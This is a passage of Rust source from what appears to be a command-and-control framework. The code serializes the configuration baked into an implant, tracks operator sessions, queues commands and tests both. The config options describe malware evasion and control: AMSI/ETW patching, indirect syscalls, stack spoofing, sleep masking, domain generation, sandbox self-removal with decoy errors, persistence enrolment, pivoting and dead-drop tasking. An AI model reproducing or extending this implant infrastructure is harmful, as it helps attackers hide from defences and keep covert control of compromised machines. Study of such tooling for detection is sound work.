            tlds: take_str_vec(cur)?,
            max_failures_per_domain: take_u32(cur)?,
        })
    }
}

impl C2Config {
    /// Pack the config into the versioned binary blob embedded in the agent.
    pub fn pack(&self) -> Vec<u8> {
        let mut out = Vec::with_capacity(256);
        out.push(CONFIG_PACK_VERSION);
        self.transport.pack_into(&mut out);
        self.profile.pack_into(&mut out);
        self.proxy.pack_into(&mut out);
        self.fallback.pack_into(&mut out);
        pack_str(&mut out, &self.server_public_key);
        pack_str(&mut out, &self.hash_salt);
        pack_str(&mut out, &self.c2_host);
        pack_str(&mut out, &self.build_id);
        out.extend_from_slice(&self.tunnel_port.to_le_bytes());
        out.extend_from_slice(&self.sleep_interval.to_le_bytes());
        out.extend_from_slice(&self.jitter_min.to_le_bytes());
        out.extend_from_slice(&self.jitter_max.to_le_bytes());
        out.extend_from_slice(&self.bloat_mb.to_le_bytes());
        out.push(self.debug as u8);
        match self.kill_date {
            None => out.push(0),
            Some(t) => { out.push(1); out.extend_from_slice(&t.to_le_bytes()); }
        }
        pack_str(&mut out, &self.challenge_key);
        match &self.sni_override {
            None => out.push(0),
            Some(s) => { out.push(1); pack_str(&mut out, s); }
        }
        pack_str_vec(&mut out, &self.alpn_protocols);
        out.push(self.hibernation_mode as u8);
        out.extend_from_slice(&(self.task_batch_size as u64).to_le_bytes());
        match &self.dga {
            None => out.push(0),
            Some(d) => { out.push(1); d.pack_into(&mut out); }
        }
        pack_str_vec(&mut out, &self.valid_parents);
        pack_str(&mut out, &self.sleep_mask);
        out.push(self.indirect_syscalls as u8);
        out.push(self.stack_spoof as u8);
        out.push(self.patch_amsi_etw as u8);
        out.push(self.heap_encrypt as u8);
        pack_str(&mut out, &self.guard_domain);
        pack_str(&mut out, &self.guard_hostname);
        out.push(self.guard_hour_start);
        out.push(self.guard_hour_end);
        out.push(self.guard_no_system as u8);
        match self.auto_pivot_port {
            None => out.push(0),
            Some(p) => { out.push(1); out.extend_from_slice(&p.to_le_bytes()); }
        }
        pack_str(&mut out, &self.country);
        pack_str(&mut out, &self.enroll_mode);
        match &self.dead_drop {
            None => out.push(0),
            Some(d) => { out.push(1); d.pack_into(&mut out); }
        }
        out.extend_from_slice(&self.update_health_timeout_secs.to_le_bytes());
        match &self.sandbox_policy {
            None => out.push(0),
            Some(s) => { out.push(1); pack_str(&mut out, s); }
        }
        match &self.decoy_message {
            None => out.push(0),
            Some(s) => { out.push(1); pack_str(&mut out, s); }
        }
        out
    }

    /// Unpack a blob produced by pack(). Strict: wrong version, truncation,
    /// bad tags, or trailing bytes all yield None. Blobs written by older
    /// builders (version 0x01, without the A7 trailing fields) unpack with
    /// those fields at their defaults.
    pub fn unpack(buf: &[u8]) -> Option<C2Config> {
        let mut cur = buf;
        let version = take_u8(&mut cur)?;
        if !(CONFIG_PACK_VERSION_V1..=CONFIG_PACK_VERSION).contains(&version) {
            return None;
        }
        let cfg_prefix = (
            TransportProtocol::take_from(&mut cur)?,
            MalleableProfile::take_from(&mut cur)?,
            ProxyConfig::take_from(&mut cur)?,
            FallbackConfig::take_from(&mut cur)?,
            take_str(&mut cur)?,
            take_str(&mut cur)?,
            take_str(&mut cur)?,
            take_str(&mut cur)?,
            take_u16(&mut cur)?,
            take_u64(&mut cur)?,
            take_u32(&mut cur)?,
            take_u32(&mut cur)?,
            take_u64(&mut cur)?,
            take_bool(&mut cur)?,
            match take_u8(&mut cur)? {
                0 => None,
                1 => Some(take_i64(&mut cur)?),
                _ => return None,
            },
            take_str(&mut cur)?,
            match take_u8(&mut cur)? {
                0 => None,
                1 => Some(take_str(&mut cur)?),
                _ => return None,
            },
            take_str_vec(&mut cur)?,
            take_bool(&mut cur)?,
            take_u64(&mut cur)? as usize,
            match take_u8(&mut cur)? {
                0 => None,
                1 => Some(DgaConfig::take_from(&mut cur)?),
                _ => return None,
            },
            take_str_vec(&mut cur)?,
            take_str(&mut cur)?,
            take_bool(&mut cur)?,
            take_bool(&mut cur)?,
            take_bool(&mut cur)?,
            take_bool(&mut cur)?,
            take_str(&mut cur)?,
            take_str(&mut cur)?,
            take_u8(&mut cur)?,
            take_u8(&mut cur)?,
            take_bool(&mut cur)?,
            match take_u8(&mut cur)? {
                0 => None,
                1 => Some(take_u16(&mut cur)?),
                _ => return None,
            },
        );
        // trailing fields: present in version 0x02 and later blobs.
        let (country, enroll_mode, dead_drop, update_health_timeout_secs) =
            if version >= 0x02 {
                (
                    take_str(&mut cur)?,
                    take_str(&mut cur)?,
                    match take_u8(&mut cur)? {
                        0 => None,
                        1 => Some(DeadDropConfig::take_from(&mut cur)?),
                        _ => return None,
                    },
                    take_u64(&mut cur)?,
                )
            } else {
                (String::new(), String::new(), None, default_update_health_timeout())
            };
        // Builder-baked sandbox decoy override: version 0x03 and later.
        let (sandbox_policy, decoy_message) = if version >= 0x03 {
            (
                match take_u8(&mut cur)? {
                    0 => None,
                    1 => Some(take_str(&mut cur)?),
                    _ => return None,
                },
                match take_u8(&mut cur)? {
                    0 => None,
                    1 => Some(take_str(&mut cur)?),
                    _ => return None,
                },
            )
        } else {
            (None, None)
        };
        if !cur.is_empty() { return None; } // strict: reject trailing bytes

        let cfg = C2Config {
            transport: cfg_prefix.0,
            profile: cfg_prefix.1,
            proxy: cfg_prefix.2,
            fallback: cfg_prefix.3,
            server_public_key: cfg_prefix.4,
            hash_salt: cfg_prefix.5,
            c2_host: cfg_prefix.6,
            build_id: cfg_prefix.7,
            tunnel_port: cfg_prefix.8,
            sleep_interval: cfg_prefix.9,
            jitter_min: cfg_prefix.10,
            jitter_max: cfg_prefix.11,
            bloat_mb: cfg_prefix.12,
            debug: cfg_prefix.13,
            kill_date: cfg_prefix.14,
            challenge_key: cfg_prefix.15,
            sni_override: cfg_prefix.16,
            alpn_protocols: cfg_prefix.17,
            hibernation_mode: cfg_prefix.18,
            task_batch_size: cfg_prefix.19,
            dga: cfg_prefix.20,
            valid_parents: cfg_prefix.21,
            sleep_mask: cfg_prefix.22,
            indirect_syscalls: cfg_prefix.23,
            stack_spoof: cfg_prefix.24,
            patch_amsi_etw: cfg_prefix.25,
            heap_encrypt: cfg_prefix.26,
            guard_domain: cfg_prefix.27,
            guard_hostname: cfg_prefix.28,
            guard_hour_start: cfg_prefix.29,
            guard_hour_end: cfg_prefix.30,
            guard_no_system: cfg_prefix.31,
            auto_pivot_port: cfg_prefix.32,
            country,
            enroll_mode,
            dead_drop,
            update_health_timeout_secs,
            sandbox_policy,
            decoy_message,
        };
        Some(cfg)
    }
}

/// Hard maximum frame size for length-prefixed transport (10 MB).
/// A malformed length prefix above this causes immediate rejection.
/// No typed-config field covers the wire frame cap - intentionally fixed.
pub fn max_frame_size() -> usize { crate::config::config().transfer.max_frame_bytes as usize }

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SessionTransport {
    Tls,
    Http,
}

pub type SessionCommandMessage = (String, Option<oneshot::Sender<u64>>);
pub type SessionCommandSender = mpsc::Sender<SessionCommandMessage>;
pub type SessionCommandReceiver = mpsc::Receiver<SessionCommandMessage>;

pub fn session_command_channel(capacity: usize) -> (SessionCommandSender, SessionCommandReceiver) {
    mpsc::channel(capacity.max(1))
}

/// Commands are operator-critical, so a full bounded queue rejects the new
/// command and logs it instead of silently evicting another pending command.
pub fn try_send_session_command(
    session_id: u32,
    tx: &SessionCommandSender,
    command: String,
    callback: Option<oneshot::Sender<u64>>,
) -> bool {
    match tx.try_send((command, callback)) {
        Ok(()) => true,
        Err(mpsc::error::TrySendError::Full(_)) => {
            tracing::warn!(session_id, "Session command channel full; command rejected");
            false
        }
        Err(mpsc::error::TrySendError::Closed(_)) => {
            tracing::warn!(session_id, "Session command channel closed; command rejected");
            false
        }
    }
}

pub struct Session {
    pub id: u32,
    pub transport: SessionTransport,
    pub computer_id: String,
    pub addr: SocketAddr,
    pub hostname: String,
    pub os: String,
    pub tx: SessionCommandSender,
    pub signing_key: SigningKey,
    pub parent_id: Option<u32>,
    pub last_seen: Arc<std::sync::atomic::AtomicI64>,
    /// Network interfaces as reported at registration.
    pub interfaces: Vec<NetworkInterface>,
    /// Whether this session is a hibernating agent.
    pub hibernation_mode: bool,
    /// Dependency ABI reported at check-in ("" = agent has no dep support).
    pub dep_abi: String,
    /// Platform tag reported at check-in ("" = unknown).
    pub platform: String,
    /// Capability names the agent asked to have resolved.
    pub capabilities: Vec<String>,
    /// Deps the agent reports as already cached.
    pub cached_deps: Vec<CachedDep>,
}

impl Session {
    pub fn touch(&self) {
        let now = chrono::Utc::now().timestamp();
        self.last_seen.store(now, std::sync::atomic::Ordering::Relaxed);
    }

    pub fn seconds_since_seen(&self) -> i64 {
        let now = chrono::Utc::now().timestamp();
        let last = self.last_seen.load(std::sync::atomic::Ordering::Relaxed);
        now - last
    }
}

pub type SharedSessions = Arc<DashMap<u32, Session>>;

#[cfg(test)]
mod tests {
    use super::*;

    fn full_config() -> C2Config {
        let mut headers = HashMap::new();
        headers.insert("Content-Type".to_string(), "application/octet-stream".to_string());
        C2Config {
            transport: TransportProtocol::Https,
            profile: MalleableProfile {
                name: "p1".into(),
                user_agent: "UA/1.0".into(),
                http_get: HttpBlock {
                    uris: vec!["/a".into(), "/b".into()],
                    headers: headers.clone(),
                    data_transform: vec![TransformStep::Base64, TransformStep::Append("GIF89a".into())],
                },
                http_post: HttpBlock {
                    uris: vec!["/c".into()],
                    headers,
                    data_transform: vec![TransformStep::Mask(vec![1, 2, 3]), TransformStep::Prepend("x".into())],
                },
                format_http: true,
            },
            proxy: ProxyConfig {
                use_system: false,
                url: "http://proxy:8080".into(),
                username: "u".into(),
                password: "p".into(),
            },
            fallback: FallbackConfig {
                endpoints: vec![
                    FallbackEndpoint {
                        host: "a.com".into(), port: 443,
                        transport: TransportProtocol::Https,
                        profile: None, proxy: None,
                        priority: 0, weight: 1, max_failures: 3,
                    },
                    FallbackEndpoint {
                        host: "b.com".into(), port: 8443,
                        transport: TransportProtocol::Tls,
                        profile: Some(MalleableProfile::default()),
                        proxy: Some(ProxyConfig::default()),
                        priority: 5, weight: 9, max_failures: 7,
                    },
                ],
                strategy: FallbackStrategy::RoundRobin,
                dead_time_secs: 120,
            },
            server_public_key: "pk".into(),
            hash_salt: "salt".into(),
            c2_host: "10.0.0.1".into(),
            build_id: "bld".into(),
            tunnel_port: 4443,
            sleep_interval: 30,
            jitter_min: 10,
            jitter_max: 20,
            bloat_mb: 7,
            debug: true,
            kill_date: Some(1_900_000_000),
            challenge_key: "ck".into(),
            sni_override: Some("cdn.example.com".into()),
            alpn_protocols: vec!["http/1.1".into()],
            hibernation_mode: true,
            task_batch_size: 4,
            dga: Some(DgaConfig {
                seed: 42, window_secs: 3600, count: 8,
                tlds: vec!["io".into()], max_failures_per_domain: 2,
            }),
            valid_parents: vec!["explorer.exe".into()],
            sleep_mask: "foliage".into(),
            indirect_syscalls: false,
            stack_spoof: true,
            patch_amsi_etw: false,
            heap_encrypt: true,
            guard_domain: "CORP*".into(),
            guard_hostname: "WKS??".into(),
            guard_hour_start: 8,
            guard_hour_end: 18,
            guard_no_system: true,
            auto_pivot_port: Some(5002),
            country: "DE".into(),
            enroll_mode: "persist".into(),
            dead_drop: Some(DeadDropConfig {
                kind: "https".into(),
                urls: vec!["https://paste.example/raw/abc".into()],
                account: String::new(),
                token: String::new(),
                refresh_secs: 900,
            }),
            update_health_timeout_secs: 45,
            sandbox_policy: Some("self-remove".into()),
            decoy_message: Some("custom loader error".into()),
        }
    }

    #[test]
    fn test_secured_command_signable_bytes_deterministic() {
        let cmd = SecuredCommand {
            session_id: "sess1".to_string(),
            counter: 42,
            nonce: 12345,
            timestamp: chrono::DateTime::parse_from_rfc3339("2024-01-15T10:30:00+00:00").unwrap().with_timezone(&chrono::Utc),
            command: "whoami".to_string(),
            signature: String::new(),
        };
        let bytes1 = cmd.get_signable_bytes();
        let bytes2 = cmd.get_signable_bytes();
        assert_eq!(bytes1, bytes2);
        assert!(!bytes1.is_empty());
    }

    #[test]
    fn test_secured_command_different_commands_different_bytes() {
        let base = SecuredCommand {
            session_id: "s".to_string(), counter: 1, nonce: 1,
            timestamp: chrono::Utc::now(), command: "cmd1".to_string(), signature: String::new(),
        };
        let other = SecuredCommand {
            session_id: "s".to_string(), counter: 1, nonce: 1,
            timestamp: base.timestamp, command: "cmd2".to_string(), signature: String::new(),
        };
        assert_ne!(base.get_signable_bytes(), other.get_signable_bytes());
    }

    #[test]
    fn test_transport_protocol_serialization() {
        // u8 variant tags: Tls=0 .. Https=4
        assert_eq!(serde_json::to_string(&TransportProtocol::Tls).unwrap(), "0");
        assert_eq!(serde_json::to_string(&TransportProtocol::Https).unwrap(), "4");
        let rt: TransportProtocol = serde_json::from_str("3").unwrap();
        assert_eq!(rt, TransportProtocol::Http);
        assert!(serde_json::from_str::<TransportProtocol>("9").is_err());
    }

    #[test]
    fn test_fallback_strategy_serialization() {
        assert_eq!(serde_json::to_string(&FallbackStrategy::RoundRobin).unwrap(), "0");
        let rt: FallbackStrategy = serde_json::from_str("3").unwrap();
        assert_eq!(rt, FallbackStrategy::Failover);
    }

    #[test]
    fn test_transform_step_serialization() {
        assert_eq!(serde_json::to_string(&TransformStep::Base64).unwrap(), "[0]");
        assert_eq!(
            serde_json::to_string(&TransformStep::Prepend("GIF89a".into())).unwrap(),
            "[3,\"GIF89a\"]"
        );
        let rt: TransformStep = serde_json::from_str("[2,[1,2,3]]").unwrap();
        match rt {
            TransformStep::Mask(k) => assert_eq!(k, vec![1u8, 2, 3]),
            _ => panic!("wrong variant"),
        }
    }

    /// Minimal positional array: required fields only; everything else must
    /// fall back to the old serde defaults.
    const MINIMAL_CONFIG_JSON: &str = r#"[
        0,
        ["default","Mozilla/5.0",[["/default"],{},[]],[["/default"],{},[]],false],
        [],
        [],
        "abc","xyz","10.0.0.1","test",4443,30,10,20
    ]"#;

    #[test]
    fn test_c2config_deserialize_minimal() {
        let config: C2Config = serde_json::from_str(MINIMAL_CONFIG_JSON).unwrap();
        assert_eq!(config.c2_host, "10.0.0.1");
        assert_eq!(config.tunnel_port, 4443);
        assert!(config.fallback.endpoints.is_empty());
        assert_eq!(config.fallback.strategy, FallbackStrategy::Priority);
        // Present-but-empty fallback seq: element defaults apply
        // (dead_time_secs = 300), matching the old `"fallback": {}` behavior.
        assert_eq!(config.fallback.dead_time_secs, 300);
        assert!(config.proxy.use_system);
        // Default sleep_mask is "none": the ekko path fatally exits the
        // Windows agent at the first passive teardown (see default_sleep_mask).
        assert_eq!(config.sleep_mask, "none");
        assert!(config.indirect_syscalls);
        assert!(config.stack_spoof);
        assert!(config.patch_amsi_etw);
        assert!(config.heap_encrypt);
        // Guardrail defaults: all permissive
        assert!(config.guard_domain.is_empty());
        assert!(config.guard_hostname.is_empty());
        assert_eq!(config.guard_hour_start, 0);
        assert_eq!(config.guard_hour_end, 0);
        assert!(!config.guard_no_system);
        // Pivot auto-cascade: disabled by default
        assert!(config.auto_pivot_port.is_none());
        assert_eq!(config.task_batch_size, 10);
        assert!(config.dga.is_none());
    }

    #[test]
    fn test_c2config_deserialize_truncated_fallback_defaults() {
        // Fallback seq with one truncated endpoint: endpoint-level defaults
        // (transport=tls, priority=0, weight=1, max_failures=5) and
        // fallback-level defaults (strategy=priority, dead_time_secs=300).
        let json = r#"[
            0,
            ["default","Mozilla/5.0",[["/default"],{},[]],[["/default"],{},[]],false],
            [],
            [[["a.com",8443]]],
            "abc","xyz","h","b",443,5,0,0
        ]"#;
        let config: C2Config = serde_json::from_str(json).unwrap();
        assert_eq!(config.fallback.endpoints.len(), 1);
        let ep = &config.fallback.endpoints[0];
        assert_eq!(ep.host, "a.com");
        assert_eq!(ep.port, 8443);
        assert_eq!(ep.transport, TransportProtocol::Tls);
        assert!(ep.profile.is_none());
        assert!(ep.proxy.is_none());
        assert_eq!(ep.priority, 0);
        assert_eq!(ep.weight, 1);
        assert_eq!(ep.max_failures, 5);
        assert_eq!(config.fallback.strategy, FallbackStrategy::Priority);
        assert_eq!(config.fallback.dead_time_secs, 300);
    }

    #[test]
    fn test_c2config_deserialize_with_fallback() {
        let json = r#"[
            4,
            ["default","Mozilla/5.0",[["/default"],{},[]],[["/default"],{},[]],false],
            [],
            [
                [["a.com",443,4],["b.com",8443,0,null,null,5]],
                0,
                120
            ],
            "","","primary.com","b1",443,5,0,0
        ]"#;
        let config: C2Config = serde_json::from_str(json).unwrap();
        assert_eq!(config.fallback.endpoints.len(), 2);
        assert_eq!(config.fallback.strategy, FallbackStrategy::RoundRobin);
        assert_eq!(config.fallback.dead_time_secs, 120);
        assert_eq!(config.fallback.endpoints[1].priority, 5);
        // Endpoint-level defaults: weight=1, max_failures=5
        assert_eq!(config.fallback.endpoints[0].weight, 1);
        assert_eq!(config.fallback.endpoints[0].max_failures, 5);
    }

    #[test]
    fn test_c2config_deserialize_evasion_and_guardrails() {
        let json = r#"[
            0,
            ["default","Mozilla/5.0",[["/default"],{},[]],[["/default"],{},[]],false],
            [],
            [],
            "k","s","10.0.0.1","b",4443,5,0,0,
            0,false,null,"",null,[],false,10,null,[],
            "foliage",false,false,false,false,
            "CORP*","DESKTOP-*",8,18,true
        ]"#;
        let config: C2Config = serde_json::from_str(json).unwrap();
        assert_eq!(config.sleep_mask, "foliage");
        assert!(!config.indirect_syscalls);
        assert!(!config.stack_spoof);
        assert!(!config.patch_amsi_etw);
        assert!(!config.heap_encrypt);
        assert_eq!(config.guard_domain, "CORP*");
        assert_eq!(config.guard_hostname, "DESKTOP-*");
        assert_eq!(config.guard_hour_start, 8);
        assert_eq!(config.guard_hour_end, 18);
        assert!(config.guard_no_system);
    }

    #[test]
    fn test_c2config_evasion_none_sleep_mask() {
        let json = r#"[
            0,
            ["default","Mozilla/5.0",[["/default"],{},[]],[["/default"],{},[]],false],
            [],
            [],
            "k","s","h","b",443,5,0,0,
            0,false,null,"",null,[],false,10,null,[],
            "none"
        ]"#;
        let config: C2Config = serde_json::from_str(json).unwrap();
        assert_eq!(config.sleep_mask, "none");
        // Other evasion fields still default to true
        assert!(config.indirect_syscalls);
        assert!(config.heap_encrypt);
    }

    #[test]
    fn test_c2config_auto_pivot_port_set() {
        let json = r#"[
            1,
            ["default","Mozilla/5.0",[["/default"],{},[]],[["/default"],{},[]],false],
            [],
            [],
            "k","s","10.0.0.1","b",5001,5,0,0,
            0,false,null,"",null,[],false,10,null,[],
            "ekko",true,true,true,true,"","",0,0,false,
            5002
        ]"#;
        let config: C2Config = serde_json::from_str(json).unwrap();
        assert_eq!(config.auto_pivot_port, Some(5002));
    }

    #[test]
    fn test_c2config_auto_pivot_port_null_explicit() {
        let json = r#"[
            1,
            ["default","Mozilla/5.0",[["/default"],{},[]],[["/default"],{},[]],false],
            [],
            [],
            "k","s","10.0.0.1","b",5001,5,0,0,
            0,false,null,"",null,[],false,10,null,[],
            "ekko",true,true,true,true,"","",0,0,false,
            null
        ]"#;
        let config: C2Config = serde_json::from_str(json).unwrap();
        assert!(config.auto_pivot_port.is_none());
    }

    #[test]
    fn test_c2config_missing_required_field_is_error() {
        // Only 11 elements: jitter_max (12th element) is missing and has no default.
        let json = r#"[
            0,
            ["default","Mozilla/5.0",[["/default"],{},[]],[["/default"],{},[]],false],
            [],
            [],
            "abc","xyz","h","b",443,30,10
        ]"#;
        assert!(serde_json::from_str::<C2Config>(json).is_err());
    }

    #[test]
    fn test_c2config_serde_round_trip_all_fields() {
        let config = full_config();
        let json = serde_json::to_string(&config).unwrap();
        // No field names may appear in the serialized form.
        for leaked in [
            "sleep_interval", "guard_domain", "c2_host", "fallback", "transport",
            "http_get", "data_transform", "dead_time_secs", "auto_pivot_port",
        ] {
            assert!(!json.contains(leaked), "field name leaked: {leaked}");
        }
        let rt: C2Config = serde_json::from_str(&json).unwrap();
        assert_eq!(rt.c2_host, config.c2_host);
        assert_eq!(rt.transport, TransportProtocol::Https);
        assert_eq!(rt.profile.name, "p1");
        assert_eq!(rt.profile.http_get.data_transform.len(), 2);
        assert_eq!(rt.proxy.url, "http://proxy:8080");
        assert!(!rt.proxy.use_system);
        assert_eq!(rt.fallback.endpoints.len(), 2);
        assert_eq!(rt.fallback.endpoints[1].weight, 9);
        assert_eq!(rt.fallback.strategy, FallbackStrategy::RoundRobin);
        assert_eq!(rt.fallback.dead_time_secs, 120);
        assert_eq!(rt.kill_date, Some(1_900_000_000));
        assert_eq!(rt.sni_override.as_deref(), Some("cdn.example.com"));
        assert_eq!(rt.task_batch_size, 4);
        assert_eq!(rt.dga.as_ref().unwrap().seed, 42);
        assert_eq!(rt.valid_parents, vec!["explorer.exe".to_string()]);
        assert_eq!(rt.sleep_mask, "foliage");
        assert!(!rt.indirect_syscalls);
        assert_eq!(rt.guard_hour_start, 8);
        assert!(rt.guard_no_system);
        assert_eq!(rt.auto_pivot_port, Some(5002));
    }

    #[test]
    fn test_c2config_pack_unpack_round_trip() {
        let config = full_config();
        let packed = config.pack();
        assert_eq!(packed[0], 0x03, "version byte must lead the blob");
        let rt = C2Config::unpack(&packed).expect("round-trip unpack");
        assert_eq!(rt.c2_host, config.c2_host);
        assert_eq!(rt.transport, TransportProtocol::Https);
        assert_eq!(rt.profile.name, "p1");
        assert_eq!(rt.profile.http_get.uris, vec!["/a".to_string(), "/b".to_string()]);
        assert_eq!(rt.profile.http_get.headers.get("Content-Type").unwrap(), "application/octet-stream");
        match &rt.profile.http_post.data_transform[0] {
            TransformStep::Mask(k) => assert_eq!(k, &vec![1u8, 2, 3]),
            _ => panic!("wrong transform variant"),
        }
        assert_eq!(rt.proxy.url, "http://proxy:8080");
        assert!(!rt.proxy.use_system);
        assert_eq!(rt.fallback.endpoints.len(), 2);
        assert_eq!(rt.fallback.endpoints[1].priority, 5);
        assert_eq!(rt.fallback.endpoints[1].proxy.as_ref().unwrap().use_system, true);
        assert_eq!(rt.fallback.strategy, FallbackStrategy::RoundRobin);
        assert_eq!(rt.fallback.dead_time_secs, 120);
        assert_eq!(rt.tunnel_port, 4443);
        assert_eq!(rt.sleep_interval, 30);
        assert_eq!(rt.jitter_min, 10);
        assert_eq!(rt.jitter_max, 20);
        assert_eq!(rt.bloat_mb, 7);
        assert!(rt.debug);
        assert_eq!(rt.kill_date, Some(1_900_000_000));
        assert_eq!(rt.challenge_key, "ck");
        assert_eq!(rt.sni_override.as_deref(), Some("cdn.example.com"));
        assert_eq!(rt.alpn_protocols, vec!["http/1.1".to_string()]);
        assert!(rt.hibernation_mode);
        assert_eq!(rt.task_batch_size, 4);
        let dga = rt.dga.as_ref().unwrap();
        assert_eq!(dga.seed, 42);
        assert_eq!(dga.tlds, vec!["io".to_string()]);
        assert_eq!(dga.max_failures_per_domain, 2);
        assert_eq!(rt.valid_parents, vec!["explorer.exe".to_string()]);
        assert_eq!(rt.sleep_mask, "foliage");
        assert!(!rt.indirect_syscalls);
        assert!(rt.stack_spoof);
        assert!(!rt.patch_amsi_etw);
        assert!(rt.heap_encrypt);
        assert_eq!(rt.guard_domain, "CORP*");
        assert_eq!(rt.guard_hostname, "WKS??");
        assert_eq!(rt.guard_hour_start, 8);
        assert_eq!(rt.guard_hour_end, 18);
        assert!(rt.guard_no_system);
        assert_eq!(rt.auto_pivot_port, Some(5002));
    }

    #[test]
    fn test_c2config_unpack_strict() {
        let config = full_config();
        let packed = config.pack();
        // Trailing bytes rejected
        let mut extra = packed.clone();
        extra.push(0xFF);
        assert!(C2Config::unpack(&extra).is_none());
        // Truncation rejected
        assert!(C2Config::unpack(&packed[..packed.len() - 1]).is_none());
        // Wrong version rejected
        let mut badver = packed.clone();
        badver[0] = 0x7F;
        assert!(C2Config::unpack(&badver).is_none());
        // Empty input rejected
        assert!(C2Config::unpack(&[]).is_none());
    }

    #[test]
    fn test_secured_command_wire_round_trip() {
        let cmd = SecuredCommand {
            session_id: "sess1".into(),
            counter: 42,
            nonce: 12345,
            timestamp: chrono::DateTime::parse_from_rfc3339("2024-01-15T10:30:00+00:00")
                .unwrap().with_timezone(&chrono::Utc),
            command: "whoami".into(),
            signature: "c2ln".into(),
        };
        let json = serde_json::to_string(&cmd).unwrap();
        let rt: SecuredCommand = serde_json::from_str(&json).unwrap();
        assert_eq!(rt.session_id, "sess1");
        assert_eq!(rt.counter, 42);
        assert_eq!(rt.nonce, 12345);
        // RFC3339 string on the wire; signable bytes must be identical.
        assert!(json.contains("2024-01-15T10:30:00"));
        assert_eq!(rt.get_signable_bytes(), cmd.get_signable_bytes());
        assert_eq!(rt.command, "whoami");
        assert_eq!(rt.signature, "c2ln");
    }

    #[test]
    fn test_command_response_wire_round_trip() {
        let resp = CommandResponse {
            request_id: 7,
            output: "out".into(),
            error: String::new(),
            exit_code: -1,
        };
        let json = serde_json::to_string(&resp).unwrap();
        assert_eq!(json, "[7,\"out\",\"\",-1]");
        let rt: CommandResponse = serde_json::from_str(&json).unwrap();
        assert_eq!(rt.request_id, 7);
        assert_eq!(rt.output, "out");
        assert_eq!(rt.exit_code, -1);
    }

    #[test]
    fn test_client_hello_wire_round_trip() {
        let hello = ClientHello {
            hostname: "wks1".into(),
            os: "windows".into(),
            computer_id: "cid".into(),
            exe_id: "eid".into(),
            build_id: "bid".into(),
            auth_hmac: "hmac".into(),
            reg_timestamp: "2024-01-15T10:30:00+00:00".into(),
            interfaces: vec![NetworkInterface {
                name: "eth0".into(),
                addresses: vec!["10.0.0.5/24".into()],
                flags: vec!["UP".into()],
            }],
            hibernation_mode: true,
            task_batch_size: 3,
            country: "DE".into(),
            enroll_pubkey: "cHVi".into(),
            enroll_sig: "c2ln".into(),
            dep_report: None,
        };
        let json = serde_json::to_string(&hello).unwrap();
        let rt: ClientHello = serde_json::from_str(&json).unwrap();
        assert_eq!(rt.hostname, "wks1");
        assert_eq!(rt.interfaces.len(), 1);
        assert_eq!(rt.interfaces[0].addresses[0], "10.0.0.5/24");
        assert!(rt.hibernation_mode);
        assert_eq!(rt.task_batch_size, 3);
        assert_eq!(rt.country, "DE");
        assert_eq!(rt.enroll_pubkey, "cHVi");
        assert_eq!(rt.enroll_sig, "c2ln");
        assert!(rt.dep_report.is_none());

        // dep_report trailing element: round trip with a populated report.
        let mut hello = hello;
        hello.dep_report = Some(DepReport {
            dep_abi: "1.0.0".into(),
            platform: "windows-x86_64".into(),
            capabilities: vec!["core".into()],
            cached_deps: vec![CachedDep {
                id: "errorsink".into(),
                version: "1.0.0".into(),
                sha256: "ab".repeat(32),
            }],
        });
        let json2 = serde_json::to_string(&hello).unwrap();
        let rt2: ClientHello = serde_json::from_str(&json2).unwrap();
        let rep = rt2.dep_report.expect("dep_report lost in round trip");
        assert_eq!(rep.dep_abi, "1.0.0");
        assert_eq!(rep.cached_deps[0].id, "errorsink");

        // Truncated hello: only required fields; optional tail defaults.
        let min: ClientHello = serde_json::from_str(
            r#"["wks2","linux","cid","eid","bid"]"#
        ).unwrap();
        assert!(min.auth_hmac.is_empty());
        assert!(min.interfaces.is_empty());
        assert!(!min.hibernation_mode);
        assert_eq!(min.task_batch_size, 10);
        // trailing metadata: absent means legacy posture.
        assert!(min.country.is_empty());
        assert!(min.enroll_pubkey.is_empty());
        assert!(min.enroll_sig.is_empty());
    }

    #[test]
    fn test_handshake_wire_round_trip() {
        let ch = HandshakeChallenge { nonce: "n".into(), server_proof: "sp".into() };
        let json = serde_json::to_string(&ch).unwrap();
        assert_eq!(json, "[\"n\",\"sp\"]");
        let rt: HandshakeChallenge = serde_json::from_str(&json).unwrap();
        assert_eq!(rt.nonce, "n");

        let resp = HandshakeResponse { hmac: "h".into() };
        let json = serde_json::to_string(&resp).unwrap();
        assert_eq!(json, "[\"h\"]");
        let rt: HandshakeResponse = serde_json::from_str(&json).unwrap();
        assert_eq!(rt.hmac, "h");
    }

    #[test]
    fn test_pivot_frame_wire_round_trip() {
        let frame = PivotFrame {
            stream_id: 1, destination: 2, source: 3,
            data: vec![9, 8, 7], metadata: "m".into(),
        };
        let json = serde_json::to_string(&frame).unwrap();
        let rt: PivotFrame = serde_json::from_str(&json).unwrap();
        assert_eq!(rt.stream_id, 1);
        assert_eq!(rt.data, vec![9u8, 8, 7]);
        assert_eq!(rt.metadata, "m");
        // metadata defaults to "" when truncated
        let min: PivotFrame = serde_json::from_str("[1,2,3,[9]]").unwrap();
        assert!(min.metadata.is_empty());
    }

    #[test]
    fn test_malleable_profile_default() {
        let p = MalleableProfile::default();
        assert_eq!(p.name, "default");
        assert!(!p.format_http);
        assert!(!p.http_get.uris.is_empty());
    }

    #[test]
    fn test_proxy_config_default() {
        let p = ProxyConfig::default();
        assert!(p.use_system);
        assert!(p.url.is_empty());
    }

    #[test]
    fn test_session_last_seen() {
        let (tx, _rx) = session_command_channel(2);
        let session = Session {
            id: 1, transport: SessionTransport::Tls,
            computer_id: "test".into(), addr: "127.0.0.1:1234".parse().unwrap(),
            hostname: "test".into(), os: "linux".into(), tx,
            signing_key: ed25519_dalek::SigningKey::from_bytes(&[0u8; 32]),
            parent_id: None,
            last_seen: std::sync::Arc::new(std::sync::atomic::AtomicI64::new(chrono::Utc::now().timestamp())),
            interfaces: vec![],
            hibernation_mode: false,
            dep_abi: String::new(),
            platform: String::new(),
            capabilities: vec![],
            cached_deps: vec![],
        };
        assert!(session.seconds_since_seen() < 2);
        session.touch();
        assert!(session.seconds_since_seen() < 2);
    }

    // ── A7 additions ─────────────────────────────────────────────────────

    #[test]
    fn test_transport_protocol_wss_tag() {
        assert_eq!(serde_json::to_string(&TransportProtocol::Wss).unwrap(), "5");
        let rt: TransportProtocol = serde_json::from_str("5").unwrap();
        assert_eq!(rt, TransportProtocol::Wss);
        // Tags above the defined range stay rejected.
        assert!(serde_json::from_str::<TransportProtocol>("6").is_err());
    }

    #[test]
    fn test_enroll_wire_round_trip() {
